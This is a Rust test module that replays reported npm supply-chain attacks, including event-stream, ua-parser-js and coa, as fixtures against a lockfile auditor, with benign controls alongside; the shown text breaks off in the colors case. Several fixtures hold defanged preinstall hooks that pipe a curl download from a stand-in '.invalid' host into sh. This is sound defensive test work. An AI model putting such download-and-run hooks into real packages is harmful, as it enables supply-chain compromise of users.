//! Deterministic, fully offline replay suite of historically reported supply-chain attack
//! patterns and benign control pull requests.
//!
//! Every case carries a base and head lockfile, an in-memory [`EvidenceBundleProvider`] with
//! registry metadata and reconstructed package archives, and the timestamp at which a reviewer
//! would plausibly have seen the pull request. Archives are reconstructions of the *reported
//! pattern* with defanged payloads that only reference `.invalid` hosts; they never contain real
//! malware or real attacker infrastructure.
//!
//! The suite runs the regular library pipeline ([`audit_lockfile_diff_with_provider`]); no rule
//! or detector knows about any case. The only replay-specific input is a deterministic Go
//! checksum-database test log key, passed through [`AuditOptions::sumdb_keys`] exactly like an
//! operator-configured private log key.

use crate::archive::{build_tar_gz_in_memory, build_zip_in_memory, compute_go_dirhash_h1};
use crate::audit_lockfile_diff_with_provider;
use crate::model::{AuditReport, Ecosystem, RuleId, Severity};
use crate::rules::AuditOptions;
use crate::time_util::parse_rfc3339_utc;
use crate::transparency::{
    build_signed_go_sumdb_proof, EvidenceBundleProvider, EvidenceRequest, RegistryPackageMeta,
};
use base64::Engine;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256, Sha512};
use std::fmt::Write as _;
use std::time::Instant;

/// Whether a case reconstructs an attack (must be blocked) or a benign control (must pass).
#[derive(Debug, Clone, Copy, Eq, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "lowercase")]
pub enum CaseKind {
    Attack,
    Benign,
}

impl CaseKind {
    pub const fn as_str(self) -> &'static str {
        match self {
            Self::Attack => "attack",
            Self::Benign => "benign",
        }
    }
}

/// One replay case: lockfile pair, offline evidence, evaluation time and expectations.
#[derive(Debug, Clone, Serialize)]
pub struct ReplayCase {
    pub id: &'static str,
    pub title: &'static str,
    /// Short public-incident note (year + one sentence), or a statement that the case is a
    /// pattern reconstruction rather than a single incident.
    pub note: &'static str,
    pub kind: CaseKind,
    pub ecosystem: Ecosystem,
    pub base_lockfile: String,
    pub head_lockfile: String,
    pub base_go_mod: Option<String>,
    pub head_go_mod: Option<String>,
    /// RFC 3339 UTC evaluation time.
    pub as_of: &'static str,
    /// Rules that must all fire (attack cases); empty for benign controls.
    pub expected_rules: &'static [RuleId],
    /// Extra trusted Go checksum-database verifier keys (the replay-only test log key).
    pub sumdb_keys: Vec<String>,
    #[serde(skip)]
    pub provider: EvidenceBundleProvider,
}

impl ReplayCase {
    /// Report label, e.g. `replay/npm-02-ua-parser-js/pnpm-lock.yaml`.
    pub fn lockfile_label(&self) -> String {
        format!("replay/{}/{}", self.id, self.ecosystem.display_name())
    }
}

/// Compact view of one active finding.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct FindingBrief {
    pub rule_id: RuleId,
    pub severity: Severity,
    pub package: String,
    pub summary: String,
}

/// Result of replaying one case.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct CaseOutcome {
    pub id: String,
    pub title: String,
    pub note: String,
    pub kind: CaseKind,
    pub ecosystem: Ecosystem,
    pub as_of: String,
    pub expected_rules: Vec<RuleId>,
    /// Distinct rule ids of active (unsuppressed) findings.
    pub fired_rules: Vec<RuleId>,
    /// Expected rules that did not fire.
    pub missing_rules: Vec<RuleId>,
    pub max_severity: Option<Severity>,
    pub pass: bool,
    /// Wall time of the audit call alone, in microseconds.
    pub audit_us: u64,
    /// Every active finding (benign controls may legitimately carry Low/Medium ones).
    pub findings: Vec<FindingBrief>,
    pub error: Option<String>,
    pub report: Option<AuditReport>,
}

/// Aggregate replay result.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ReplaySummary {
    pub attack_total: usize,
    pub attack_passed: usize,
    pub benign_total: usize,
    pub benign_passed: usize,
    /// Benign controls with at least one active finding at High or above.
    pub benign_high_false_positives: usize,
    /// Benign controls carrying Low/Medium findings (allowed, recorded for transparency).
    pub benign_with_low_or_medium: usize,
    /// `"<passed>/<total>"` attack recall.
    pub attack_recall: String,
    /// `"<false positives>/<total>"` benign High-or-worse false-positive rate.
    pub benign_false_positive_rate: String,
    /// Sum of per-case audit times (microseconds).
    pub total_audit_us: u64,
    /// Time spent building cases: archives, digests, signed proofs, bundles (microseconds).
    pub setup_us: u64,
    pub all_passed: bool,
    pub cases: Vec<CaseOutcome>,
}

/// Run one case through the full library pipeline.
pub fn run_case(case: &ReplayCase) -> CaseOutcome {
    let mut outcome = CaseOutcome {
        id: case.id.to_string(),
        title: case.title.to_string(),
        note: case.note.to_string(),
        kind: case.kind,
        ecosystem: case.ecosystem,
        as_of: case.as_of.to_string(),
        expected_rules: case.expected_rules.to_vec(),
        fired_rules: Vec::new(),
        missing_rules: case.expected_rules.to_vec(),
        max_severity: None,
        pass: false,
        audit_us: 0,
        findings: Vec::new(),
        error: None,
        report: None,
    };
    let as_of = match parse_rfc3339_utc(case.as_of) {
        Ok(ts) => ts,
        Err(e) => {
            outcome.error = Some(format!("invalid as_of: {e}"));
            return outcome;
        }
    };
    let mut opts = AuditOptions::new(case.lockfile_label(), as_of);
    opts.sumdb_keys = case.sumdb_keys.clone();

    let start = Instant::now();
    let result = audit_lockfile_diff_with_provider(
        case.ecosystem,
        &case.base_lockfile,
        &case.head_lockfile,
        case.base_go_mod.as_deref(),
        case.head_go_mod.as_deref(),
        &opts,
        &case.provider,
        None,
    );
    outcome.audit_us = u64::try_from(start.elapsed().as_micros()).unwrap_or(u64::MAX);

    let report = match result {
        Ok(r) => r,
        Err(e) => {
            outcome.error = Some(e.to_string());
            return outcome;
        }
    };

    let active: Vec<_> = report.findings.iter().filter(|f| !f.suppressed).collect();
    let mut fired: Vec<RuleId> = active.iter().map(|f| f.rule_id).collect();
    fired.sort();
    fired.dedup();
    outcome.max_severity = active.iter().map(|f| f.severity).max();
    outcome.missing_rules = case
        .expected_rules
        .iter()
        .copied()
        .filter(|r| !fired.contains(r))
        .collect();
    outcome.findings = active
        .iter()
        .map(|f| FindingBrief {
            rule_id: f.rule_id,
            severity: f.severity,
            package: format!("{}@{}", f.package_name, f.package_version),
            summary: f.summary.clone(),
        })
        .collect();
    outcome.fired_rules = fired;
    let blocks = outcome.max_severity.is_some_and(|s| s >= Severity::High);
    outcome.pass = match case.kind {
        CaseKind::Attack => outcome.missing_rules.is_empty() && blocks,
        CaseKind::Benign => !blocks,
    };
    outcome.report = Some(report);
    outcome
}

/// Aggregate outcomes into a summary.
pub fn summarize(outcomes: Vec<CaseOutcome>, setup_us: u64) -> ReplaySummary {
    let count = |kind: CaseKind, pass: Option<bool>| {
        outcomes
            .iter()
            .filter(|o| o.kind == kind && pass.is_none_or(|p| o.pass == p))
            .count()
    };
    let attack_total = count(CaseKind::Attack, None);
    let attack_passed = count(CaseKind::Attack, Some(true));
    let benign_total = count(CaseKind::Benign, None);
    let benign_passed = count(CaseKind::Benign, Some(true));
    let benign_high_false_positives = outcomes
        .iter()
        .filter(|o| o.kind == CaseKind::Benign && o.max_severity >= Some(Severity::High))
        .count();
    let benign_with_low_or_medium = outcomes
        .iter()
        .filter(|o| o.kind == CaseKind::Benign && !o.findings.is_empty())
        .count();
    let total_audit_us = outcomes.iter().map(|o| o.audit_us).sum();
    ReplaySummary {
        attack_total,
        attack_passed,
        benign_total,
        benign_passed,
        benign_high_false_positives,
        benign_with_low_or_medium,
        attack_recall: format!("{attack_passed}/{attack_total}"),
        benign_false_positive_rate: format!("{benign_high_false_positives}/{benign_total}"),
        total_audit_us,
        setup_us,
        all_passed: outcomes.iter().all(|o| o.pass),
        cases: outcomes,
    }
}

/// Build every case and run it; setup time and audit time are measured separately.
/// Robustness check: re-run every attack case as if the pull request were reviewed
/// `delay_days` later, when the fresh-publish signal (LRD-005) has expired. Returns the
/// ids of attack cases still blocked at High or above, and the number of attack cases.
pub fn late_review_blocked(delay_days: i64) -> (Vec<String>, usize) {
    let mut blocked = Vec::new();
    let mut total = 0;
    for case in cases().into_iter().filter(|c| c.kind == CaseKind::Attack) {
        total += 1;
        let Ok(as_of) = parse_rfc3339_utc(case.as_of) else {
            continue;
        };
        let mut opts = AuditOptions::new(case.lockfile_label(), as_of + delay_days * 86_400);
        opts.sumdb_keys = case.sumdb_keys.clone();
        let report = audit_lockfile_diff_with_provider(
            case.ecosystem,
            &case.base_lockfile,
            &case.head_lockfile,
            case.base_go_mod.as_deref(),
            case.head_go_mod.as_deref(),
            &opts,
            &case.provider,
            None,
        );
        if let Ok(r) = report {
            if r.max_severity.is_some_and(|s| s >= Severity::High) {
                blocked.push(case.id.to_string());
            }
        }
    }
    (blocked, total)
}

pub fn run_all() -> ReplaySummary {
    run_selected(None).unwrap_or_else(|| summarize(Vec::new(), 0))
}

/// Run all cases, or only the case with id `only`. Returns `None` for an unknown id.
pub fn run_selected(only: Option<&str>) -> Option<ReplaySummary> {
    let start = Instant::now();
    let mut all = cases();
    let setup_us = u64::try_from(start.elapsed().as_micros()).unwrap_or(u64::MAX);
    if let Some(id) = only {
        all.retain(|c| c.id == id);
        if all.is_empty() {
            return None;
        }
    }
    let outcomes = all.iter().map(run_case).collect();
    Some(summarize(outcomes, setup_us))
}

// ---------------------------------------------------------------------------
// Fixture helpers
// ---------------------------------------------------------------------------

/// Replay-only Go checksum-database test log (deterministic Ed25519 seed).
const REPLAY_SUMDB_NAME: &str = "sum.replay.example";
const REPLAY_SUMDB_SEED: [u8; 32] = [0x5e; 32];

const CRATES_IO: &str = "registry+https://github.com/rust-lang/crates.io-index";
const PYPI_SIMPLE: &str = "https://pypi.org/simple";

fn hex256(data: &[u8]) -> String {
    hex::encode(Sha256::digest(data))
}

fn sri512(data: &[u8]) -> String {
    format!(
        "sha512-{}",
        base64::engine::general_purpose::STANDARD.encode(Sha512::digest(data))
    )
}

fn tgz(files: &[(&str, &str)]) -> Vec<u8> {
    let entries: Vec<(&str, &[u8])> = files.iter().map(|(p, d)| (*p, d.as_bytes())).collect();
    build_tar_gz_in_memory(&entries).expect("in-memory tar.gz fixture")
}

fn zip(files: &[(String, String)]) -> Vec<u8> {
    let entries: Vec<(&str, &[u8])> = files
        .iter()
        .map(|(p, d)| (p.as_str(), d.as_bytes()))
        .collect();
    build_zip_in_memory(&entries).expect("in-memory zip fixture")
}

fn meta(published_at: &str, publisher: &str, maintainers: &[&str]) -> RegistryPackageMeta {
    RegistryPackageMeta {
        published_at: Some(published_at.to_string()),
        publisher: Some(publisher.to_string()),
        maintainers: maintainers.iter().map(|m| m.to_string()).collect(),
        ..RegistryPackageMeta::default()
    }
}

// --- npm / pnpm ------------------------------------------------------------

fn npm_package_json(name: &str, version: &str, scripts: &[(&str, &str)]) -> String {
    let mut obj = serde_json::Map::new();
    obj.insert("name".into(), name.into());
    obj.insert("version".into(), version.into());
    obj.insert("main".into(), "index.js".into());
    if !scripts.is_empty() {
        let mut s = serde_json::Map::new();
        for (k, v) in scripts {
            s.insert((*k).to_string(), (*v).into());
        }
        obj.insert("scripts".into(), serde_json::Value::Object(s));
    }
    serde_json::to_string_pretty(&serde_json::Value::Object(obj)).expect("package.json fixture")
}

fn npm_tgz(name: &str, version: &str, scripts: &[(&str, &str)]) -> Vec<u8> {
    let pj = npm_package_json(name, version, scripts);
    tgz(&[
        ("package/package.json", &pj),
        ("package/index.js", "module.exports = {};\n"),
    ])
}

fn npm_registry_tarball(name: &str, version: &str) -> String {
    let leaf = name.rsplit('/').next().unwrap_or(name);
    format!("https://registry.npmjs.org/{name}/-/{leaf}-{version}.tgz")
}

struct NpmPkg<'a> {
    name: &'a str,
    version: &'a str,
    integrity: String,
    tarball: Option<String>,
    requires_build: bool,
    deps: &'a [(&'a str, &'a str)],
}

fn npm(name: &'static str, version: &'static str) -> NpmPkg<'static> {
    NpmPkg {
        name,
        version,
        integrity: sri512(format!("npm:{name}@{version}").as_bytes()),
        tarball: None,
        requires_build: false,
        deps: &[],
    }
}

impl<'a> NpmPkg<'a> {
    fn deps(mut self, deps: &'a [(&'a str, &'a str)]) -> Self {
        self.deps = deps;
        self
    }
    fn build(mut self) -> Self {
        self.requires_build = true;
        self
    }
    fn integrity_of(mut self, archive: &[u8]) -> Self {
        self.integrity = sri512(archive);
        self
    }
    fn tarball(mut self, url: &str) -> Self {
        self.tarball = Some(url.to_string());
        self
    }
}

fn yaml_key(s: &str) -> String {
    if s.starts_with('@') {
        format!("'{s}'")
    } else {
        s.to_string()
    }
}

fn pnpm_resolution(p: &NpmPkg<'_>) -> String {
    match &p.tarball {
        Some(t) => format!("{{integrity: {}, tarball: {t}}}", p.integrity),
        None => format!("{{integrity: {}}}", p.integrity),
    }
}

/// `(name, specifier, version)` direct dependencies.
type Direct<'a> = &'a [(&'a str, &'a str, &'a str)];

fn pnpm_v6(direct: Direct<'_>, dev: Direct<'_>, pkgs: &[NpmPkg<'_>]) -> String {
    let mut out = String::from(
        "lockfileVersion: '6.0'\n\nsettings:\n  autoInstallPeers: true\n  excludeLinksFromLockfile: false\n",
    );
    for (section, list) in [("dependencies", direct), ("devDependencies", dev)] {
        if list.is_empty() {
            continue;
        }
        let _ = write!(out, "\n{section}:\n");
        for (name, spec, ver) in list {
            let _ = write!(
                out,
                "  {}:\n    specifier: {spec}\n    version: {ver}\n",
                yaml_key(name)
            );
        }
    }
    out.push_str("\npackages:\n");
    for p in pkgs {
        let _ = write!(
            out,
            "\n  /{}@{}:\n    resolution: {}\n",
            p.name,
            p.version,
            pnpm_resolution(p)
        );
        if !p.deps.is_empty() {
            out.push_str("    dependencies:\n");
            for (d, v) in p.deps {
                let _ = writeln!(out, "      {}: {v}", yaml_key(d));
            }
        }
        out.push_str("    dev: false\n");
        if p.requires_build {
            out.push_str("    requiresBuild: true\n");
        }
    }
    out
}

fn pnpm_v9(direct: Direct<'_>, dev: Direct<'_>, pkgs: &[NpmPkg<'_>]) -> String {
    let mut out = String::from(
        "lockfileVersion: '9.0'\n\nsettings:\n  autoInstallPeers: true\n  excludeLinksFromLockfile: false\n\nimporters:\n\n  .:\n",
    );
    for (section, list) in [("dependencies", direct), ("devDependencies", dev)] {
        if list.is_empty() {
            continue;
        }
        let _ = writeln!(out, "    {section}:");
        for (name, spec, ver) in list {
            let _ = write!(
                out,
                "      {}:\n        specifier: {spec}\n        version: {ver}\n",
                yaml_key(name)
            );
        }
    }
    out.push_str("\npackages:\n");
    for p in pkgs {
        let _ = write!(
            out,
            "\n  {}:\n    resolution: {}\n",
            yaml_key(&format!("{}@{}", p.name, p.version)),
            pnpm_resolution(p)
        );
    }
    out.push_str("\nsnapshots:\n");
    for p in pkgs {
        let key = yaml_key(&format!("{}@{}", p.name, p.version));
        if p.deps.is_empty() {
            let _ = write!(out, "\n  {key}: {{}}\n");
        } else {
            let _ = write!(out, "\n  {key}:\n    dependencies:\n");
            for (d, v) in p.deps {
                let _ = writeln!(out, "      {}: {v}", yaml_key(d));
            }
        }
    }
    out
}

// --- PyPI / uv -------------------------------------------------------------

struct PyPkg<'a> {
    name: &'a str,
    version: &'a str,
    sdist: Option<(String, String)>,
    wheels: Vec<(String, String)>,
    deps: &'a [&'a str],
}

fn pypi_url(file: &str) -> String {
    let first = file.chars().next().unwrap_or('x').to_ascii_lowercase();
    let project = file.split('-').next().unwrap_or(file);
    let tag = if file.ends_with(".whl") {
        "py3"
    } else {
        "source"
    };
    format!("https://files.pythonhosted.org/packages/{tag}/{first}/{project}/{file}")
}

fn py(name: &'static str, version: &'static str) -> PyPkg<'static> {
    PyPkg {
        name,
        version,
        sdist: None,
        wheels: Vec::new(),
        deps: &[],
    }
}

fn dist_name(name: &str) -> String {
    name.replace('-', "_")
}

impl<'a> PyPkg<'a> {
    fn deps(mut self, deps: &'a [&'a str]) -> Self {
        self.deps = deps;
        self
    }
    fn sdist(mut self, bytes: Option<&[u8]>) -> Self {
        let file = format!("{}-{}.tar.gz", dist_name(self.name), self.version);
        let hash = match bytes {
            Some(b) => hex256(b),
            None => hex256(format!("pypi:{file}").as_bytes()),
        };
        self.sdist = Some((pypi_url(&file), hash));
        self
    }
    fn wheel(mut self, tag: &str, bytes: Option<&[u8]>) -> Self {
        let file = format!("{}-{}-{tag}.whl", dist_name(self.name), self.version);
        let hash = match bytes {
            Some(b) => hex256(b),
            None => hex256(format!("pypi:{file}").as_bytes()),
        };
        self.wheels.push((pypi_url(&file), hash));
        self
    }
}

fn uv_lock(project: &str, direct: &[&str], pkgs: &[PyPkg<'_>]) -> String {
    let mut out = String::from("version = 1\nrevision = 1\nrequires-python = \">=3.12\"\n");
    let _ = write!(
        out,
        "\n[[package]]\nname = \"{project}\"\nversion = \"0.1.0\"\nsource = {{ virtual = \".\" }}\ndependencies = [\n"
    );
    for d in direct {
        let _ = writeln!(out, "    {{ name = \"{d}\" }},");
    }
    out.push_str("]\n");
    for p in pkgs {
        let _ = write!(
            out,
            "\n[[package]]\nname = \"{}\"\nversion = \"{}\"\nsource = {{ registry = \"{PYPI_SIMPLE}\" }}\n",
            p.name, p.version
        );
        if !p.deps.is_empty() {
            out.push_str("dependencies = [\n");
            for d in p.deps {
                let _ = writeln!(out, "    {{ name = \"{d}\" }},");
            }
            out.push_str("]\n");
        }
        if let Some((url, hash)) = &p.sdist {
            let _ = writeln!(
                out,
                "sdist = {{ url = \"{url}\", hash = \"sha256:{hash}\" }}"
            );
        }
        if !p.wheels.is_empty() {
            out.push_str("wheels = [\n");
            for (url, hash) in &p.wheels {
                let _ = writeln!(out, "    {{ url = \"{url}\", hash = \"sha256:{hash}\" }},");
            }
            out.push_str("]\n");
        }
    }
    out
}

fn sdist_archive(name: &str, version: &str, setup_py: &str) -> Vec<u8> {
    let root = format!("{}-{version}", dist_name(name));
    let pkg_info = format!("Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n");
    tgz(&[
        (&format!("{root}/PKG-INFO"), &pkg_info),
        (&format!("{root}/setup.py"), setup_py),
    ])
}

fn wheel_archive(name: &str, version: &str, extra: &[(&str, &str)]) -> Vec<u8> {
    let dist = dist_name(name);
    let mut files = vec![
        (
            format!("{dist}/__init__.py"),
            "__version__ = \"replay\"\n".to_string(),
        ),
        (
            format!("{dist}-{version}.dist-info/METADATA"),
            format!("Metadata-Version: 2.1\nName: {name}\nVersion: {version}\n"),
        ),
    ];
    for (p, d) in extra {
        files.push(((*p).to_string(), (*d).to_string()));
    }
    zip(&files)
}

// --- crates.io / Cargo.lock ------------------------------------------------

struct CratePkg<'a> {
    name: &'a str,
    version: &'a str,
    source: Option<String>,
    checksum: Option<String>,
    deps: &'a [&'a str],
}

fn krate(name: &'static str, version: &'static str) -> CratePkg<'static> {
    CratePkg {
        name,
        version,
        source: Some(CRATES_IO.to_string()),
        checksum: Some(hex256(format!("crate:{name}@{version}").as_bytes())),
        deps: &[],
    }
}

impl<'a> CratePkg<'a> {
    fn deps(mut self, deps: &'a [&'a str]) -> Self {
        self.deps = deps;
        self
    }
    fn checksum_of(mut self, archive: &[u8]) -> Self {
        self.checksum = Some(hex256(archive));
        self
    }
    fn source(mut self, source: &str, checksum: Option<String>) -> Self {
        self.source = Some(source.to_string());
        self.checksum = checksum;
        self
    }
}

fn cargo_lock(root: &str, root_deps: &[&str], pkgs: &[CratePkg<'_>]) -> String {
    let mut out = String::from(
        "# This file is automatically @generated by Cargo.\n# It is not intended for manual editing.\nversion = 4\n",
    );
    let root_pkg = CratePkg {
        name: root,
        version: "0.1.0",
        source: None,
        checksum: None,
        deps: root_deps,
    };
    let mut entries: Vec<&CratePkg<'_>> = pkgs.iter().chain(std::iter::once(&root_pkg)).collect();
    entries.sort_by(|a, b| a.name.cmp(b.name).then_with(|| a.version.cmp(b.version)));
    for p in entries {
        let _ = write!(
            out,
            "\n[[package]]\nname = \"{}\"\nversion = \"{}\"\n",
            p.name, p.version
        );
        if let Some(s) = &p.source {
            let _ = writeln!(out, "source = \"{s}\"");
        }
        if let Some(c) = &p.checksum {
            let _ = writeln!(out, "checksum = \"{c}\"");
        }
        if !p.deps.is_empty() {
            out.push_str("dependencies = [\n");
            for d in p.deps {
                let _ = writeln!(out, " \"{d}\",");
            }
            out.push_str("]\n");
        }
    }
    out
}

fn crate_archive(
    name: &str,
    version: &str,
    manifest_extra: &str,
    files: &[(&str, &str)],
) -> Vec<u8> {
    let root = format!("{name}-{version}");
    let manifest = format!(
        "[package]\nname = \"{name}\"\nversion = \"{version}\"\nedition = \"2021\"\n{manifest_extra}"
    );
    let mut owned: Vec<(String, String)> = vec![(format!("{root}/Cargo.toml"), manifest)];
    for (p, d) in files {
        owned.push((format!("{root}/{p}"), (*d).to_string()));
    }
    let refs: Vec<(&str, &str)> = owned
        .iter()
        .map(|(p, d)| (p.as_str(), d.as_str()))
        .collect();
    tgz(&refs)
}

// --- Go / go.sum -------------------------------------------------------------

struct GoModule {
    path: &'static str,
    version: &'static str,
    zip: Vec<u8>,
    zip_h1: String,
    mod_h1: String,
}

fn go_module(path: &'static str, version: &'static str, files: &[(&str, &str)]) -> GoModule {
    let go_mod = format!("module {path}\n\ngo 1.21\n");
    let prefix = format!("{path}@{version}");
    let mut entries = vec![(format!("{prefix}/go.mod"), go_mod.clone())];
    for (p, d) in files {
        entries.push((format!("{prefix}/{p}"), (*d).to_string()));
    }
    let zip_bytes = zip(&entries);
    let zip_h1 = compute_go_dirhash_h1(&zip_bytes).expect("go module dirhash");
    let mod_zip = zip(&[("go.mod".to_string(), go_mod)]);
    let mod_h1 = compute_go_dirhash_h1(&mod_zip).expect("go.mod dirhash");
    GoModule {
        path,
        version,
        zip: zip_bytes,
        zip_h1,
        mod_h1,
    }
}

impl GoModule {
    fn sum_lines(&self) -> String {
        format!(
            "{p} {v} {z}\n{p} {v}/go.mod {m}\n",
            p = self.path,
            v = self.version,
            z = self.zip_h1,
            m = self.mod_h1
        )
    }

    /// Insert metadata (with a signed 2-leaf checksum-database proof of `record`) and the zip.
    fn register(
        &self,
        bundle: &mut EvidenceBundleProvider,
        record: &str,
        published: &str,
    ) -> String {
        let sibling = "golang.org/x/mod v0.22.0 h1:replay-sibling-leaf\n";
        let proof = build_signed_go_sumdb_proof(
            REPLAY_SUMDB_SEED,
            REPLAY_SUMDB_NAME,
            record,
            Some(sibling),
        );
        let key = proof.verifier_key.clone().unwrap_or_default();
        bundle.insert_metadata(
            Ecosystem::GoSum,
            self.path,
            self.version,
            RegistryPackageMeta {
                published_at: Some(published.to_string()),
                go_sumdb_proof: Some(proof),
                ..RegistryPackageMeta::default()
            },
        );
        bundle.insert_archive(Ecosystem::GoSum, self.path, self.version, self.zip.clone());
        key
    }
}

fn go_mod_file(requires: &[(&str, &str)]) -> String {
    let mut out = String::from("module example.com/replay/service\n\ngo 1.22\n\nrequire (\n");
    for (p, v) in requires {
        let _ = writeln!(out, "\t{p} {v}");
    }
    out.push_str(")\n");
    out
}

// ---------------------------------------------------------------------------
// Cases
// ---------------------------------------------------------------------------

use RuleId::{Lrd001, Lrd002, Lrd003, Lrd004, Lrd005, Lrd006, Lrd007, Lrd008, Lrd011, Lrd012};

#[allow(clippy::too_many_arguments)]
fn case(
    id: &'static str,
    title: &'static str,
    note: &'static str,
    kind: CaseKind,
    ecosystem: Ecosystem,
    as_of: &'static str,
    expected_rules: &'static [RuleId],
    base: String,
    head: String,
    provider: EvidenceBundleProvider,
) -> ReplayCase {
    ReplayCase {
        id,
        title,
        note,
        kind,
        ecosystem,
        base_lockfile: base,
        head_lockfile: head,
        base_go_mod: None,
        head_go_mod: None,
        as_of,
        expected_rules,
        sumdb_keys: Vec::new(),
        provider,
    }
}

/// All 29 attack cases followed by the 12 benign controls.
pub fn cases() -> Vec<ReplayCase> {
    let mut out = Vec::with_capacity(41);
    out.extend(npm_cases());
    out.extend(pypi_cases());
    out.extend(cargo_cases());
    out.extend(go_cases());
    out.extend(benign_cases());
    out
}

const NPM: Ecosystem = Ecosystem::Pnpm;
const NPM_LOCK: Ecosystem = Ecosystem::Npm;
const PY: Ecosystem = Ecosystem::Uv;
const POETRY: Ecosystem = Ecosystem::Poetry;
const CARGO: Ecosystem = Ecosystem::Cargo;
const GO: Ecosystem = Ecosystem::GoSum;
const ATTACK: CaseKind = CaseKind::Attack;
const BENIGN: CaseKind = CaseKind::Benign;

fn npm_cases() -> Vec<ReplayCase> {
    let mut v = Vec::new();

    // npm-01: event-stream ownership transfer + flatmap-stream injection.
    {
        let mut b = EvidenceBundleProvider::new();
        b.insert_metadata(
            NPM,
            "event-stream",
            "3.3.4",
            meta(
                "2015-05-28T08:00:00Z",
                "original-maintainer",
                &["original-maintainer"],
            ),
        );
        b.insert_metadata(
            NPM,
            "event-stream",
            "3.3.6",
            meta(
                "2018-09-09T10:00:00Z",
                "transferred-maintainer",
                &["transferred-maintainer"],
            ),
        );
        b.insert_metadata(
            NPM,
            "flatmap-stream",
            "0.1.1",
            meta(
                "2018-10-05T10:00:00Z",
                "transferred-maintainer",
                &["transferred-maintainer"],
            ),
        );
        b.insert_archive(
            NPM,
            "flatmap-stream",
            "0.1.1",
            npm_tgz("flatmap-stream", "0.1.1", &[]),
        );
        let base = pnpm_v6(
            &[("event-stream", "^3.3.4", "3.3.4")],
            &[],
            &[
                npm("event-stream", "3.3.4").deps(&[("map-stream", "0.1.0"), ("through", "2.3.8")]),
                npm("map-stream", "0.1.0"),
                npm("through", "2.3.8"),
            ],
        );
        let head = pnpm_v6(
            &[("event-stream", "^3.3.4", "3.3.6")],
            &[],
            &[
                npm("event-stream", "3.3.6").deps(&[
                    ("flatmap-stream", "0.1.1"),
                    ("map-stream", "0.1.0"),
                    ("through", "2.3.8"),
                ]),
                npm("flatmap-stream", "0.1.1"),
                npm("map-stream", "0.1.0"),
                npm("through", "2.3.8"),
            ],
        );
        v.push(case(
            "npm-01-event-stream",
            "event-stream maintainer transfer pulls in a fresh flatmap-stream combo-squat",
            "2018: reported that a newly added event-stream maintainer introduced the flatmap-stream dependency, whose 0.1.1 release carried an obfuscated payload aimed at a cryptocurrency wallet app; replay time is shortly after that release (time of day approximate).",
            ATTACK, NPM, "2018-10-05T12:00:00Z", &[Lrd005, Lrd006, Lrd008], base, head, b,
        ));
    }

    // npm-02: ua-parser-js hijacked release with preinstall payload.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["project-maintainer"];
        b.insert_metadata(
            NPM,
            "ua-parser-js",
            "0.7.28",
            meta("2021-04-24T10:00:00Z", "project-maintainer", maint),
        );
        b.insert_metadata(
            NPM,
            "ua-parser-js",
            "0.7.29",
            meta("2021-10-22T12:15:00Z", "project-maintainer", maint),
        );
        let old = npm_tgz("ua-parser-js", "0.7.28", &[]);
        let new = npm_tgz(
            "ua-parser-js",
            "0.7.29",
            &[(
                "preinstall",
                "curl -sSf https://payload.invalid/ua/install.sh | sh",
            )],
        );
        let base = pnpm_v6(
            &[("ua-parser-js", "^0.7.28", "0.7.28")],
            &[],
            &[npm("ua-parser-js", "0.7.28").integrity_of(&old)],
        );
        let head = pnpm_v6(
            &[("ua-parser-js", "^0.7.28", "0.7.29")],
            &[],
            &[npm("ua-parser-js", "0.7.29").integrity_of(&new).build()],
        );
        b.insert_archive(NPM, "ua-parser-js", "0.7.28", old);
        b.insert_archive(NPM, "ua-parser-js", "0.7.29", new);
        v.push(case(
            "npm-02-ua-parser-js",
            "ua-parser-js account hijack adds a preinstall download-and-run script",
            "2021: reported that ua-parser-js versions 0.7.29, 0.8.0 and 1.0.0 were published from a hijacked maintainer account with a preinstall script fetching a miner and credential stealer; payload reconstructed and defanged (time of day approximate).",
            ATTACK, NPM, "2021-10-22T14:15:00Z", &[Lrd003, Lrd005], base, head, b,
        ));
    }

    // npm-03: coa hijacked release (transitive via svgo).
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["coa-maintainer"];
        b.insert_metadata(
            NPM,
            "coa",
            "2.0.2",
            meta("2018-12-03T09:00:00Z", "coa-maintainer", maint),
        );
        b.insert_metadata(
            NPM,
            "coa",
            "2.0.3",
            meta("2021-11-04T12:00:00Z", "coa-maintainer", maint),
        );
        let old = npm_tgz("coa", "2.0.2", &[]);
        let new = npm_tgz("coa", "2.0.3", &[(
            "preinstall",
            "node -e \"require('child_process').exec('curl -s https://payload.invalid/coa/c | sh')\"",
        )]);
        let base = pnpm_v6(
            &[("svgo", "^1.3.2", "1.3.2")],
            &[],
            &[
                npm("coa", "2.0.2").integrity_of(&old),
                npm("svgo", "1.3.2").deps(&[("coa", "2.0.2")]),
            ],
        );
        let head = pnpm_v6(
            &[("svgo", "^1.3.2", "1.3.2")],
            &[],
            &[
                npm("coa", "2.0.3").integrity_of(&new).build(),
                npm("svgo", "1.3.2").deps(&[("coa", "2.0.3")]),
            ],
        );
        b.insert_archive(NPM, "coa", "2.0.2", old);
        b.insert_archive(NPM, "coa", "2.0.3", new);
        v.push(case(
            "npm-03-coa",
            "coa hijacked patch release with preinstall payload, pulled in transitively",
            "2021: reported that hijacked coa (and rc) releases shipped a preinstall script that downloaded a credential-stealing payload; the releases were removed within hours, so the replay runs before removal (time of day approximate).",
            ATTACK, NPM, "2021-11-04T14:00:00Z", &[Lrd003, Lrd005], base, head, b,
        ));
    }

    // npm-04: colors protestware sabotage release.
    {
        let mut b = EvidenceBundleProvider::new();
        let maint = &["colors-maintainer"];
        b.insert_metadata(
            NPM,
            "colors",
            "1.4.0",
            meta("2019-09-22T10:00:00Z", "colors-maintainer", maint),
        );
        b.insert_metadata(
            NPM,
            "colors",
            "1.4.1",
            meta("2022-01-07T22:00:00Z", "colors-maintainer", maint),
        );
        b.insert_archive(NPM, "colors", "1.4.0", npm_tgz("colors", "1.4.0", &[]));
        b.insert_archive(NPM, "colors", "1.4.1", npm_tgz("colors", "1.4.1", &[]));
        let base = pnpm_v9(
            &[("colors", "^1.4.0", "1.4.0")],
            &[],
            &[npm("colors", "1.4.0")],
        );
        let head = pnpm_v9(
            &[("colors", "^1.4.0", "1.4.1")],
            &[],
            &[npm("colors", "1.4.1")],
        );
        v.push(case(
            "npm-04-colors",
